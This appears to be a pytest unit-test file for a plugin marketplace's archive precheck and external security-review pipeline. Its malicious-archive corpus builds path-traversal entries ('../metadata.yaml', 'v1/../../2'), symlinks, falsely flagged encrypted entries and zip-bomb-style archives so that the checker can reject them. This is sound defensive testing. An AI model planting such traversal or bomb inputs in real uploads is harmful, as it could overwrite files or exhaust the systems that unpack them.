from __future__ import annotations

import asyncio
import io
import json
import stat
import zipfile
from collections.abc import Callable, Mapping
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any
from unittest.mock import patch

import httpx
import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

from app.artifacts.archive import ArchivePrechecker, PrecheckError
from app.artifacts.diff import DIFF_TOOL_VERSION
from app.artifacts.external_review import ExternalReviewClient
from app.artifacts.external_review_contract import (
    CALLBACK_PATH,
    DISPATCH_PATH,
    ReviewReport,
    ReviewRequest,
    ReviewRequestAccepted,
    canonical_json_bytes,
    dispatch_idempotency_key,
)
from app.artifacts.external_review_evidence import materialize_review_report
from app.artifacts.external_review_signing import build_headers, generate_nonce, unix_timestamp
from app.artifacts.github_source import GithubSourceClient
from app.artifacts.jobs import ArtifactJobRunner
from app.artifacts.models import JobType
from app.artifacts.policy import parse_review_policy
from app.artifacts.policy_service import ReviewPolicyService
from app.artifacts.repository import ArtifactRepository, InMemoryArtifactRepository
from app.artifacts.service import ArtifactService
from app.artifacts.storage import ArtifactStorageError, LocalArtifactStorage
from app.config import load_settings
from app.downloads import normalize_publication_download_url
from app.main import format_astrbot_plugin
from app.store import InMemoryMarketStore
from test_artifact_repository import artifact_payload, make_repository

pytestmark = pytest.mark.unit


VERSION_LOOKUP_SOURCE = (
    "import requests\n"
    "import subprocess\n"
    "release = requests.get('https://example.invalid/versions').text\n"
    "subprocess.run(['python', '--version'], check=True)\n"
)


def plugin_zip(
    *,
    main_source: str = "print('safe')\n",
    wrapped: bool = False,
    version: str = "v1.0.0",
    name: str = "astrbot_plugin_demo",
    repo: str = "https://github.com/alice/astrbot_plugin_demo",
    extra_files: dict[str, str] | None = None,
) -> bytes:
    prefix = f"{name}-commit/" if wrapped else ""
    metadata = "\n".join(
        [
            f"name: {name}",
            "display_name: Demo",
            "desc: Demo plugin",
            f"version: {version}",
            "author: Alice",
            f"repo: {repo}",
            "",
        ]
    )
    output = io.BytesIO()
    with zipfile.ZipFile(output, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(f"{prefix}metadata.yaml", metadata)
        archive.writestr(f"{prefix}main.py", main_source)
        archive.writestr(f"{prefix}README.md", "# Demo\n")
        for path, content in (extra_files or {}).items():
            archive.writestr(f"{prefix}{path}", content)
    return output.getvalue()


def advanced_policy_payload(astrbot_version: str = "4.26.5") -> dict[str, Any]:
    return {
        "schema_version": "1",
        "required_stages": ["static", "diff"],
        "runtime_targets": [],
        "limits": {
            "cpu": 1,
            "memory_mb": 768,
            "pids": 128,
            "timeout_seconds": 120,
        },
        "network_profiles": {"install": "pypi-only-v1", "smoke": "none"},
        "llm": {"enabled": False},
        "malware": {"clamav": False},
        "dependency": {"enabled": False},
        "routing": {"auto_approve": False, "manual_review_at": "low"},
    }


async def byte_stream(payload: bytes):
    yield payload[:17]
    yield payload[17:]


class _MemoryRedis:
    def __init__(self) -> None:
        self.keys: set[str] = set()

    async def set(self, key: str, value: str, *, nx: bool = False, ex: int = 0) -> bool:
        del value, ex
        if nx and key in self.keys:
            return False
        self.keys.add(key)
        return True


def _pem_pair() -> tuple[str, str, Ed25519PrivateKey, Ed25519PrivateKey]:
    market_priv = Ed25519PrivateKey.generate()
    peer_priv = Ed25519PrivateKey.generate()
    market_pem = market_priv.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    ).decode("utf-8")
    peer_pub_pem = (
        peer_priv.public_key()
        .public_bytes(
            serialization.Encoding.PEM,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        .decode("utf-8")
    )
    return market_pem, peer_pub_pem, market_priv, peer_priv


def _build_signed_report(
    *,
    request_row: Mapping[str, Any],
    peer_priv: Ed25519PrivateKey,
    key_id: str = "rev-k1",
    reviewer_id: str = "reviewer-lab-1",
    findings: list[dict[str, Any]] | None = None,
    tree_sha256: str = "",
    size_bytes: int = 128,
    now: datetime | None = None,
) -> tuple[dict[str, str], bytes]:
    started = (now or datetime.now(UTC)) - timedelta(seconds=10)
    completed = now or datetime.now(UTC)
    archive_sha = str(request_row["source_snapshot"]["archive_sha256"])
    resolved_tree = tree_sha256 or str(request_row["source_snapshot"]["tree_sha256"])
    resolved_size = int(request_row["source_snapshot"].get("size_bytes") or size_bytes)
    required_checks = list(request_row["target_snapshot"]["required_checks"])
    checks: list[dict[str, Any]] = [
        {
            "id": "archive_verify",
            "status": "completed",
            "duration_ms": 50,
            "version": "archive-verify-1.0.0",
            "reason": "",
            "evidence": {
                "meta": {},
                "scope": "full",
                "archive_sha256": archive_sha,
                "tree_sha256": resolved_tree,
                "archive_size_bytes": resolved_size,
                "changed_path_count": 0,
                "changed_paths": [],
            },
        },
        {
            "id": "static_ast_graph",
            "status": "completed",
            "duration_ms": 100,
            "version": "static-rules-v3",
            "reason": "",
            "evidence": {
                "meta": {},
                "static": {
                    "ruleset_version": "py-rules-v3",
                    "scanned_file_count": 3,
                    "finding_count": len(findings or []),
                    "entrypoints": ["main.py"],
                },
                "import_graph": {
                    "tool_version": "import-graph-v2",
                    "complete": True,
                    "node_count": 1,
                    "edge_count": 0,
                    "reachable_path_count": 1,
                    "unreachable_path_count": 0,
                    "entrypoints": ["main.py"],
                },
            },
        },
    ]
    report_payload = {
        "schema_version": "1.2",
        "request_id": str(request_row["request_id"]),
        "attempt": int(request_row["attempt"]),
        "artifact_id": str(request_row["artifact_id"]),
        "policy_version_id": str(request_row["policy_version_id"]),
        "archive_sha256": archive_sha,
        "sequence": 1,
        "status": "completed",
        "error_code": "",
        "engine": {
            "name": "astrbot-external-reviewer",
            "version": "1.2.0",
            "snapshot": {"meta": {}},
        },
        "started_at": started.isoformat().replace("+00:00", "Z"),
        "completed_at": completed.isoformat().replace("+00:00", "Z"),
        "source_verification": {
            "archive_sha256": archive_sha,
            "tree_sha256": resolved_tree,
            "archive_size_bytes": resolved_size,
            "scope": "full",
        },
        "checks": checks,
        "coverage": {
            "required_checks": required_checks,
            "completed": sorted({"archive_verify", "static_ast_graph", *required_checks}),
            "blocked": [],
            "skipped": [],
            "degraded": [],
            "failed": [],
            "complete": True,
            "targets": [],
        },
        "findings": list(findings or []),
        "suggested_category": "other",
        "risk_level": "critical"
        if any(f.get("severity") == "critical" for f in (findings or []))
        else "info",
        "recommendation": "reject" if findings else "manual_review",
        "summary": "External review completed",
        "key_points": ["Checked static AST and archive digests."],
    }
    report = ReviewReport.model_validate(report_payload)
    body = canonical_json_bytes(report)
    headers = build_headers(
        key_id=key_id,
        sender=reviewer_id,
        private_key=peer_priv,
        method="POST",
        path=CALLBACK_PATH,
        body=body,
        timestamp=unix_timestamp(completed),
        nonce=generate_nonce(),
    )
    return headers, body


def _make_external_transport(
    *,
    repository: ArtifactRepository | None = None,
    peer_priv: Ed25519PrivateKey,
    findings_factory: Callable[[Mapping[str, Any]], list[dict[str, Any]]] | None = None,
) -> httpx.MockTransport:
    dispatched: dict[str, ReviewRequest] = {}

    def handler(request: httpx.Request) -> httpx.Response:
        if request.method == "POST" and request.url.path == DISPATCH_PATH:
            parsed = ReviewRequest.model_validate_json(request.content)
            expected_idem = dispatch_idempotency_key(parsed.request_id, parsed.attempt)
            assert request.headers.get("x-review-idempotency-key") == expected_idem
            dispatched[parsed.request_id] = parsed
            now = datetime.now(UTC)
            accepted = ReviewRequestAccepted(
                schema_version="1.2",
                request_id=parsed.request_id,
                attempt=parsed.attempt,
                external_job_id=f"ext-job-{parsed.request_id}",
                status="queued",
                accepted_at=now,
                deadline_at=now + timedelta(minutes=30),
                queue_position=1,
            )
            return httpx.Response(202, content=canonical_json_bytes(accepted))

        if request.method == "GET" and request.url.path.startswith("/v1/review-requests/"):
            req_id = request.url.path.rsplit("/", 1)[-1]
            parsed = dispatched.get(req_id)
            if parsed is not None:
                request_row: Mapping[str, Any] = {
                    "request_id": parsed.request_id,
                    "attempt": parsed.attempt,
                    "artifact_id": parsed.artifact_id,
                    "policy_version_id": parsed.policy_version_id,
                    "source_snapshot": {
                        "archive_sha256": parsed.source.archive_sha256,
                        "tree_sha256": parsed.source.tree_sha256,
                        "size_bytes": parsed.source.archive_size_bytes,
                    },
                    "target_snapshot": {
                        "required_checks": [
                            check.value for check in parsed.technical_context.required_checks
                        ]
                    },
                }
            else:
                if repository is None:
                    return httpx.Response(
                        404, json={"error_code": "not_found", "message": "missing"}
                    )
                row = getattr(repository, "external_review_requests", {}).get(req_id)
                if row is None:
                    return httpx.Response(
                        404, json={"error_code": "not_found", "message": "missing"}
                    )
                request_row = row
            findings = findings_factory(request_row) if findings_factory is not None else []
            headers, body = _build_signed_report(
                request_row=request_row,
                peer_priv=peer_priv,
                findings=findings,
            )
            return httpx.Response(200, content=body, headers=headers)

        return httpx.Response(404, json={"error_code": "not_found", "message": "unknown"})

    return httpx.MockTransport(handler)


async def _activate_compatible_policy(
    repository: ArtifactRepository | None,
    *,
    version: str = "pipeline-policy-1",
    astrbot_version: str = "4.26.5",
) -> dict[str, Any]:
    if repository is None:
        raise AssertionError("repository is required")
    service = ReviewPolicyService(repository)
    actor = {"role": "core_admin", "nickname": "core"}
    payload = advanced_policy_payload(astrbot_version)
    draft = await service.create_draft(
        version=version,
        policy=payload,
        actor=actor,
        request_id=f"{version}-create",
        idempotency_key=f"{version}-create",
    )
    return await service.activate(
        draft["id"],
        actor=actor,
        request_id=f"{version}-activate",
        idempotency_key=f"{version}-activate",
        reason=f"Activate {version}",
    )


def _external_settings(
    tmp_path: Path,
    *,
    market_pem: str,
    peer_pub_pem: str,
    web_url: str = "https://plugins.example.test",
    extra_env: Mapping[str, str] | None = None,
):
    return load_settings(
        {
            "ARTIFACTS_ENABLED": "true",
            "ARTIFACT_LOCAL_ROOT": str(tmp_path / "storage"),
            "ARTIFACT_CDN_BASE_URL": "https://cdn.example.test",
            "ARTIFACT_ADVANCED_REVIEW_ENABLED": "true",
            "DATABASE_URL": "postgresql://example.invalid/market",
            "WEB_URL": web_url,
            "EXTERNAL_REVIEW_ENDPOINT": "https://reviewer.example.test",
            "EXTERNAL_REVIEW_CALLBACK_URL": f"{web_url.rstrip('/')}{CALLBACK_PATH}",
            "EXTERNAL_REVIEW_REVIEWER_ID": "reviewer-lab-1",
            "EXTERNAL_REVIEW_SIGNING_KEY_ID": "market-k1",
            "EXTERNAL_REVIEW_SIGNING_PRIVATE_KEY": market_pem,
            "EXTERNAL_REVIEW_PEER_PUBLIC_KEYS": json.dumps(
                {"reviewer-lab-1": {"rev-k1": peer_pub_pem}}
            ),
            **(extra_env or {}),
        }
    )


def test_precheck_accepts_github_wrapper_and_rejects_path_traversal(tmp_path: Path) -> None:
    settings = load_settings({}).artifacts
    valid_path = tmp_path / "valid.zip"
    valid_path.write_bytes(plugin_zip(wrapped=True))

    result = ArchivePrechecker(settings).inspect(
        valid_path,
        expected_repo="https://github.com/alice/astrbot_plugin_demo",
    )

    assert result.version == "v1.0.0"
    assert result.normalized_version == "1.0.0"
    assert {item.path for item in result.members} == {"README.md", "main.py", "metadata.yaml"}

    malicious_path = tmp_path / "malicious.zip"
    with zipfile.ZipFile(malicious_path, "w") as archive:
        archive.writestr("../metadata.yaml", "name: bad")
    with pytest.raises(PrecheckError, match="路径穿越") as captured:
        ArchivePrechecker(settings).inspect(
            malicious_path,
            expected_repo="https://github.com/alice/astrbot_plugin_demo",
        )
    assert captured.value.code == "path_traversal"


def test_precheck_rejects_resource_abuse_and_unsupported_files(tmp_path: Path) -> None:
    too_many = tmp_path / "too-many.zip"
    too_many.write_bytes(plugin_zip())
    limited = load_settings({"ARTIFACT_MAX_FILES": "2"}).artifacts
    with pytest.raises(PrecheckError) as file_count_error:
        ArchivePrechecker(limited).inspect(
            too_many,
            expected_repo="https://github.com/alice/astrbot_plugin_demo",
        )
    assert file_count_error.value.code == "too_many_files"

    for suffix in (".so", ".wasm"):
        native = tmp_path / f"native{suffix}.zip"
        native.write_bytes(plugin_zip(extra_files={f"payload{suffix}": "binary-payload"}))
        with pytest.raises(PrecheckError) as native_error:
            ArchivePrechecker(load_settings({}).artifacts).inspect(
                native,
                expected_repo="https://github.com/alice/astrbot_plugin_demo",
            )
        assert native_error.value.code == "native_binary_not_supported"

    text_pkg = tmp_path / "text-types.zip"
    text_pkg.write_bytes(
        plugin_zip(
            extra_files={
                "hooks.pth": "import os\n",
                "settings.cfg": "[plugin]\nmode = safe\n",
            }
        )
    )
    inspected = ArchivePrechecker(load_settings({}).artifacts).inspect(
        text_pkg,
        expected_repo="https://github.com/alice/astrbot_plugin_demo",
    )
    by_path = {member.path: member for member in inspected.members}
    assert by_path["hooks.pth"].is_text is True
    assert by_path["hooks.pth"].line_count == 1
    assert by_path["settings.cfg"].is_text is True
    assert by_path["settings.cfg"].line_count == 2

    lfs = tmp_path / "lfs.zip"
    lfs.write_bytes(
        plugin_zip(
            extra_files={
                "model.dat": "version https://git-lfs.github.com/spec/v1\noid sha256:deadbeef\n"
            }
        )
    )
    with pytest.raises(PrecheckError) as lfs_error:
        ArchivePrechecker(load_settings({}).artifacts).inspect(
            lfs,
            expected_repo="https://github.com/alice/astrbot_plugin_demo",
        )
    assert lfs_error.value.code == "git_lfs_not_supported"


def test_precheck_malicious_archive_corpus(tmp_path: Path) -> None:
    metadata = "\n".join(
        [
            "name: astrbot_plugin_demo",
            "display_name: Demo",
            "desc: Demo plugin",
            "version: v1.0.0",
            "author: Alice",
            "repo: https://github.com/alice/astrbot_plugin_demo",
            "",
        ]
    )

    def archive_bytes(
        entries: list[tuple[str, str]], *, symlink: str = "", encrypted: bool = False
    ) -> bytes:
        output = io.BytesIO()
        with zipfile.ZipFile(output, "w", compression=zipfile.ZIP_DEFLATED) as archive:
            for path, content in entries:
                if path == symlink:
                    info = zipfile.ZipInfo(path)
                    info.external_attr = (stat.S_IFLNK | 0o777) << 16
                    archive.writestr(info, content)
                else:
                    archive.writestr(path, content)
        payload = bytearray(output.getvalue())
        if encrypted:
            for signature, flag_offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
                position = payload.find(signature)
                assert position >= 0
                flags = int.from_bytes(payload[position + flag_offset : position + flag_offset + 2])
                payload[position + flag_offset : position + flag_offset + 2] = (flags | 1).to_bytes(
                    2, "little"
                )
        return bytes(payload)

    valid_entries = [("metadata.yaml", metadata), ("main.py", "print('safe')\n")]
    cases: list[tuple[str, bytes, dict[str, str], str]] = [
        ("invalid", b"not-a-zip", {}, "invalid_zip"),
        ("empty", archive_bytes([]), {}, "empty_archive"),
        ("metadata-missing", archive_bytes([("main.py", "pass\n")]), {}, "metadata_missing"),
        (
            "entrypoint-missing",
            archive_bytes([("metadata.yaml", metadata)]),
            {},
            "entrypoint_missing",
        ),
        (
            "metadata-ambiguous",
            archive_bytes(valid_entries + [("metadata.yml", metadata)]),
            {},
            "metadata_ambiguous",
        ),
        (
            "required-field",
            archive_bytes(
                [("metadata.yaml", metadata.replace("author: Alice\n", "")), valid_entries[1]]
            ),
            {},
            "metadata_required_field_missing",
        ),
        (
            "invalid-name",
            archive_bytes(
                [
                    ("metadata.yaml", metadata.replace("astrbot_plugin_demo", "Bad Plugin", 1)),
                    valid_entries[1],
                ]
            ),
            {},
            "plugin_name_invalid",
        ),
        (
            "unsafe-version",
            archive_bytes(
                [("metadata.yaml", metadata.replace("v1.0.0", "v1/../../2")), valid_entries[1]]
            ),
            {},
            "version_path_unsafe",
        ),
        (
            "invalid-version",
            archive_bytes(
                [("metadata.yaml", metadata.replace("v1.0.0", "release")), valid_entries[1]]
            ),
            {},
            "version_invalid",
        ),
        (
            "repo-mismatch",
            archive_bytes(
                [
                    (
                        "metadata.yaml",
                        metadata.replace(
                            "alice/astrbot_plugin_demo", "mallory/astrbot_plugin_demo"
                        ),
                    ),
                    valid_entries[1],
                ]
            ),
            {},
            "metadata_repo_mismatch",
        ),
        (
            "yaml-alias",
            archive_bytes(
                [
                    ("metadata.yaml", metadata + "shared: &shared value\nalias: *shared\n"),
                    valid_entries[1],
                ]
            ),
            {},
            "metadata_alias_not_allowed",
        ),
        (
            "yaml-duplicate-key",
            archive_bytes([("metadata.yaml", metadata + "name: duplicate\n"), valid_entries[1]]),
            {},
            "metadata_invalid",
        ),
        (
            "duplicate-casefold-path",
            archive_bytes(valid_entries + [("MAIN.py", "pass\n")]),
            {},
            "duplicate_path",
        ),
        (
            "symlink",
            archive_bytes(valid_entries + [("linked.py", "main.py")], symlink="linked.py"),
            {},
            "symlink_not_allowed",
        ),
        (
            "encrypted",
            archive_bytes(valid_entries, encrypted=True),
            {},
            "encrypted_entry",
        ),
        (
            "submodule",
            archive_bytes(valid_entries + [(".gitmodules", "[submodule 'x']\n")]),
            {},
            "submodule_not_supported",
        ),
        (
            "path-depth",
            archive_bytes(valid_entries + [("a/b/c.py", "pass\n")]),
            {"ARTIFACT_MAX_PATH_DEPTH": "2"},
            "path_too_deep",
        ),
        (
            "file-size",
            archive_bytes(valid_entries + [("large.txt", "x" * 513)]),
            {"ARTIFACT_MAX_FILE_BYTES": "512"},
            "file_too_large",
        ),
        (
            "unpacked-size",
            archive_bytes(valid_entries),
            {"ARTIFACT_MAX_UNPACKED_BYTES": "64"},
            "archive_unpacked_too_large",
        ),
        (
            "compression-ratio",
            archive_bytes(valid_entries + [("zeros.txt", "0" * 5000)]),
            {"ARTIFACT_MAX_COMPRESSION_RATIO": "2"},
            "zip_bomb_suspected",
        ),
    ]

    for name, payload, env, expected_code in cases:
        archive_path = tmp_path / f"{name}.zip"
        archive_path.write_bytes(payload)
        with pytest.raises(PrecheckError) as captured:
            ArchivePrechecker(load_settings(env).artifacts).inspect(
                archive_path,
                expected_repo="https://github.com/alice/astrbot_plugin_demo",
            )
        assert captured.value.code == expected_code, name


def test_external_report_materialization_verifies_py006_flow_and_redacts_secrets() -> None:
    archive_sha = "a" * 64
    tree_sha = "b" * 64
    file_sha = "c" * 64
    request_row = {
        "request_id": "xrv_py006_1",
        "attempt": 1,
        "artifact_id": "artifact-py006",
        "policy_version_id": "policy-py006",
        "source_snapshot": {
            "archive_sha256": archive_sha,
            "tree_sha256": tree_sha,
            "size_bytes": 512,
        },
        "target_snapshot": {"required_checks": ["static_ast_graph"]},
    }
    artifact = {
        "id": "artifact-py006",
        "archive_sha256": archive_sha,
        "tree_sha256": tree_sha,
        "policy_version_id": "policy-py006",
    }
    files = [{"id": "f-main", "path": "main.py", "sha256": file_sha, "line_count": 10}]
    policy = parse_review_policy(advanced_policy_payload())
    _, _, _, peer_priv = _pem_pair()

    _, raw_body = _build_signed_report(
        request_row=request_row,
        peer_priv=peer_priv,
        findings=[
            {
                "check_id": "static_ast_graph",
                "rule_id": "PY006",
                "severity": "high",
                "category": "download_and_execute",
                "path": "main.py",
                "line_start": 2,
                "line_end": 4,
                "file_sha256": file_sha,
                "message": "Downloads payload and executes with Bearer sk-secret-token-value1234",
                "evidence_excerpt": (
                    '{"source":"response_body","source_line":2,"sink":"execution","sink_line":4}'
                ),
                "deterministic": True,
            },
            {
                "check_id": "static_ast_graph",
                "rule_id": "PY006",
                "severity": "critical",
                "category": "download_and_execute",
                "path": "main.py",
                "line_start": 7,
                "line_end": 7,
                "file_sha256": file_sha,
                "message": "Unconfirmed version lookup",
                "evidence_excerpt": "flow_confirmed=true; unconfirmed lookup",
                "deterministic": True,
            },
        ],
    )
    report = ReviewReport.model_validate_json(raw_body)
    evidence = materialize_review_report(
        report=report,
        request_row=request_row,
        artifact=artifact,
        policy=policy,
        artifact_files=files,
        precheck_selection_data={},
    )
    confirmed = next(item for item in evidence.findings if item["line_start"] == 2)
    unconfirmed = next(item for item in evidence.findings if item["line_start"] == 7)
    assert (confirmed["severity"], confirmed["deterministic"]) == ("critical", True)
    assert (unconfirmed["severity"], unconfirmed["deterministic"]) == ("medium", False)
    assert "sk-secret-token-value1234" not in json.dumps(evidence.findings)
    assert evidence.has_deterministic_blocker is True


def test_history_lookup_failure_happens_before_quarantine_write(
    tmp_path: Path, monkeypatch
) -> None:
    async def scenario() -> None:
        market_pem, peer_pub_pem, _, _ = _pem_pair()
        settings = _external_settings(tmp_path, market_pem=market_pem, peer_pub_pem=peer_pub_pem)
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
                "category": "other",
            },
        )
        updated_plugin = store.update_plugin_metadata(plugin["id"], {"repo_version": "v1.0.0"})
        assert updated_plugin is not None
        plugin = updated_plugin
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root, settings.artifacts.cdn_base_url
        )
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )

        async def fail_history_lookup(plugin_id: str, archive_sha256: str) -> dict[str, Any] | None:
            del plugin_id, archive_sha256
            raise RuntimeError("history lookup failed")

        monkeypatch.setattr(repository, "get_artifact_by_sha", fail_history_lookup)
        try:
            with pytest.raises(RuntimeError, match="history lookup failed"):
                await service.submit_upload(
                    precheck_config=settings.artifacts,
                    plugin=plugin,
                    user=owner,
                    stream=byte_stream(plugin_zip()),
                )
            assert not list(storage.quarantine_root.rglob("source.zip"))
        finally:
            await service.close()

    asyncio.run(scenario())


def test_full_single_track_pipeline_publishes_immutable_version_and_gates_feed(
    tmp_path: Path,
) -> None:
    async def scenario() -> tuple[
        dict[str, Any],
        dict[str, Any],
        dict[str, Any],
        list[tuple[str, str, int | None]],
    ]:
        market_pem, peer_pub_pem, _, peer_priv = _pem_pair()
        settings = _external_settings(
            tmp_path,
            market_pem=market_pem,
            peer_pub_pem=peer_pub_pem,
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
                "category": "other",
            },
        )
        updated_plugin = store.update_plugin_metadata(plugin["id"], {"repo_version": "v1.0.0"})
        assert updated_plugin is not None
        plugin = updated_plugin
        repository = InMemoryArtifactRepository(store)
        await _activate_compatible_policy(repository)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root, settings.artifacts.cdn_base_url
        )
        publish_calls: list[tuple[str, str, int | None]] = []
        real_publish = storage.publish_if_absent

        async def recording_publish(
            source_key: str,
            published_key: str,
            expected_sha256: str,
            *,
            expected_size_bytes: int | None = None,
        ):
            publish_calls.append((published_key, expected_sha256, expected_size_bytes))
            return await real_publish(
                source_key,
                published_key,
                expected_sha256,
                expected_size_bytes=expected_size_bytes,
            )

        github = GithubSourceClient()
        service = ArtifactService(
            repository=repository,
            storage=storage,
            github=github,
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )
        transport = _make_external_transport(repository=repository, peer_priv=peer_priv)
        client = ExternalReviewClient(settings.artifacts.external_review, transport=transport)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id="single-track-worker",
            lease_seconds=60,
            poll_seconds=1,
            advanced_review_enabled=True,
            external_review_settings=settings.artifacts.external_review,
            external_review_client=client,
            redis_client=_MemoryRedis(),
        )
        try:
            submitted = await service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(plugin_zip()),
            )
            # 1: precheck -> enqueues diff_graph
            assert await runner.run_once() == 1
            # 2: diff_graph(stage="diff") -> orchestrator registers external_review_dispatch
            assert await runner.run_once() == 1
            assert len(repository.external_review_requests) == 1
            # 3: external_review_dispatch -> accepted -> queued
            assert await runner.run_once() == 1
            req = next(iter(repository.external_review_requests.values()))
            assert req["phase"] == "queued"
            # 4: make reconcile due -> run_once enqueues and executes reconcile -> route_review
            req["next_reconcile_at"] = datetime.now(UTC) - timedelta(seconds=1)
            assert await runner.run_once() == 1
            # 5: route_review -> RoutingStage -> pending_review
            assert await runner.run_once() == 1

            pending = await repository.get_artifact(submitted["id"])
            assert pending and pending["review_status"] == "pending_review"

            await service.approve(
                artifact_id=submitted["id"],
                reviewer={"id": "admin-user", "internal_username": "admin"},
                reason="manual review passed",
                idempotency_key="approve-demo-v1",
            )
            with patch.object(storage, "publish_if_absent", new=recording_publish):
                assert await runner.run_once() == 1
            published = await repository.get_artifact(submitted["id"])
            assert published and published["publication_status"] == "published"
            assert published["download_url"] is None
            package_url = normalize_publication_download_url(published, settings.web_url)
            assert package_url == (
                f"https://plugins.example.test/packages/{plugin['id']}/{submitted['id']}"
            )

            await repository.enqueue_job(
                {
                    "artifact_id": submitted["id"],
                    "type": "publish",
                    "payload": {"expected_repo_version": "v1.0.0"},
                    "idempotency_key": "recover-published-event",
                }
            )
            with patch.object(storage, "publish_if_absent", new=recording_publish):
                assert await runner.run_once() == 1
            published = await repository.get_artifact(submitted["id"])
            assert published and published["publication_status"] == "published"

            await repository.enqueue_job(
                {
                    "artifact_id": submitted["id"],
                    "type": "cleanup_orphan",
                    "payload": {"published_key": published["published_key"]},
                    "idempotency_key": "cleanup-published-object-race",
                }
            )
            assert await runner.run_once() == 1
            assert await storage.stat_published(published["published_key"]) is not None

            current_plugin = store.get_plugin(plugin["id"])
            assert current_plugin is not None
            stable_feed = format_astrbot_plugin(
                {
                    **current_plugin,
                    "_artifact_publication_checked": True,
                    "published_version": published["version"],
                    "artifact_publication_status": published["publication_status"],
                    "artifact_download_url": package_url,
                },
                plugin["name"],
            )
            store.update_plugin_metadata(
                plugin["id"], {"repo_version": "v1.1.0", "version": "v1.1.0"}
            )
            changed_plugin = store.get_plugin(plugin["id"])
            assert changed_plugin is not None
            changed_feed = format_astrbot_plugin(
                {
                    **changed_plugin,
                    "_artifact_publication_checked": True,
                    "published_version": published["version"],
                    "artifact_publication_status": published["publication_status"],
                    "artifact_download_url": package_url,
                },
                plugin["name"],
            )
            return stable_feed, changed_feed, published, publish_calls
        finally:
            await runner.close()
            await service.close()

    stable_feed, changed_feed, published, publish_calls = asyncio.run(scenario())

    assert publish_calls == [
        (published["published_key"], published["archive_sha256"], published["size_bytes"])
    ]
    assert stable_feed["version"] == "v1.0.0"
    assert stable_feed["download_url"] == (
        f"https://plugins.example.test/packages/{published['plugin_id']}/{published['id']}"
    )
    assert changed_feed["version"] == "v1.1.0"
    assert changed_feed["repo"] == "https://github.com/alice/astrbot_plugin_demo"
    assert "download_url" not in changed_feed


def test_advanced_precheck_fixes_policy_before_active_policy_changes(tmp_path: Path) -> None:
    async def scenario() -> tuple[
        dict[str, Any],
        dict[str, Any],
        dict[str, Any],
        dict[str, Any],
        list[dict[str, Any]],
        dict[str, Any],
    ]:
        market_pem, peer_pub_pem, _, peer_priv = _pem_pair()
        settings = _external_settings(
            tmp_path / "policy",
            market_pem=market_pem,
            peer_pub_pem=peer_pub_pem,
        )
        store = InMemoryMarketStore()
        owner = store.upsert_github_user({"id": "100", "login": "alice", "name": "Alice"})
        plugin = store.register_plugin(
            owner,
            {
                "name": "astrbot_plugin_demo",
                "display_name": "Demo",
                "desc": "Demo plugin",
                "author": "Alice",
                "repo": "https://github.com/alice/astrbot_plugin_demo",
                "tags": [],
                "category": "other",
            },
        )
        repository = InMemoryArtifactRepository(store)
        storage = LocalArtifactStorage(
            settings.artifacts.local_root,
            settings.artifacts.cdn_base_url,
        )
        artifact_service = ArtifactService(
            repository=repository,
            storage=storage,
            github=GithubSourceClient(),
            max_upload_bytes=settings.artifacts.max_upload_bytes,
        )
        await _activate_compatible_policy(
            repository, version="pipeline-policy-1", astrbot_version="4.26.5"
        )
        transport = _make_external_transport(repository=repository, peer_priv=peer_priv)
        client = ExternalReviewClient(settings.artifacts.external_review, transport=transport)
        runner = ArtifactJobRunner(
            repository=repository,
            storage=storage,
            prechecker=ArchivePrechecker(settings.artifacts),
            worker_id="policy-worker",
            lease_seconds=60,
            poll_seconds=1,
            advanced_review_enabled=True,
            external_review_settings=settings.artifacts.external_review,
            external_review_client=client,
            redis_client=_MemoryRedis(),
        )
        try:
            submitted = await artifact_service.submit_upload(
                precheck_config=settings.artifacts,
                plugin=plugin,
                user=owner,
                stream=byte_stream(plugin_zip()),
            )
            assert await runner.run_once() == 1
            after_precheck = await repository.get_artifact(submitted["id"])
            assert after_precheck
            diff_job = next(job for job in repository.jobs.values() if job["type"] == "diff_graph")

            second_policy = await _activate_compatible_policy(
                repository, version="pipeline-policy-2", astrbot_version="4.27.0"
            )
            assert await runner.run_once() == 1
            after_diff = await repository.get_artifact(submitted["id"])
            assert after_diff
            assert await runner.run_once() == 1
            req = next(iter(repository.external_review_requests.values()))
            req["next_reconcile_at"] = datetime.now(UTC) - timedelta(seconds=1)
            assert await runner.run_once() == 1
            route_job = next(
                job for job in repository.jobs.values() if job["type"] == "route_review"
            )
            assert await runner.run_once() == 1
            pending = await repository.get_artifact(submitted["id"])
            assert pending
            return (
                after_diff,
                pending,
                diff_job,
                route_job,
                await repository.list_review_runs(submitted["id"]),
                second_policy,
            )
        finally:
            await runner.close()
            await artifact_service.close()

    after_diff, artifact, diff_job, route_job, runs, active_policy = asyncio.run(scenario())

    assert after_diff["review_status"] == "scanning"
    assert artifact["review_status"] == "pending_review"
    assert artifact["policy_version_id"] == diff_job["policy_version_id"]
    assert artifact["policy_version_id"] == route_job["policy_version_id"]
    assert {run["policy_version_id"] for run in runs} == {artifact["policy_version_id"]}
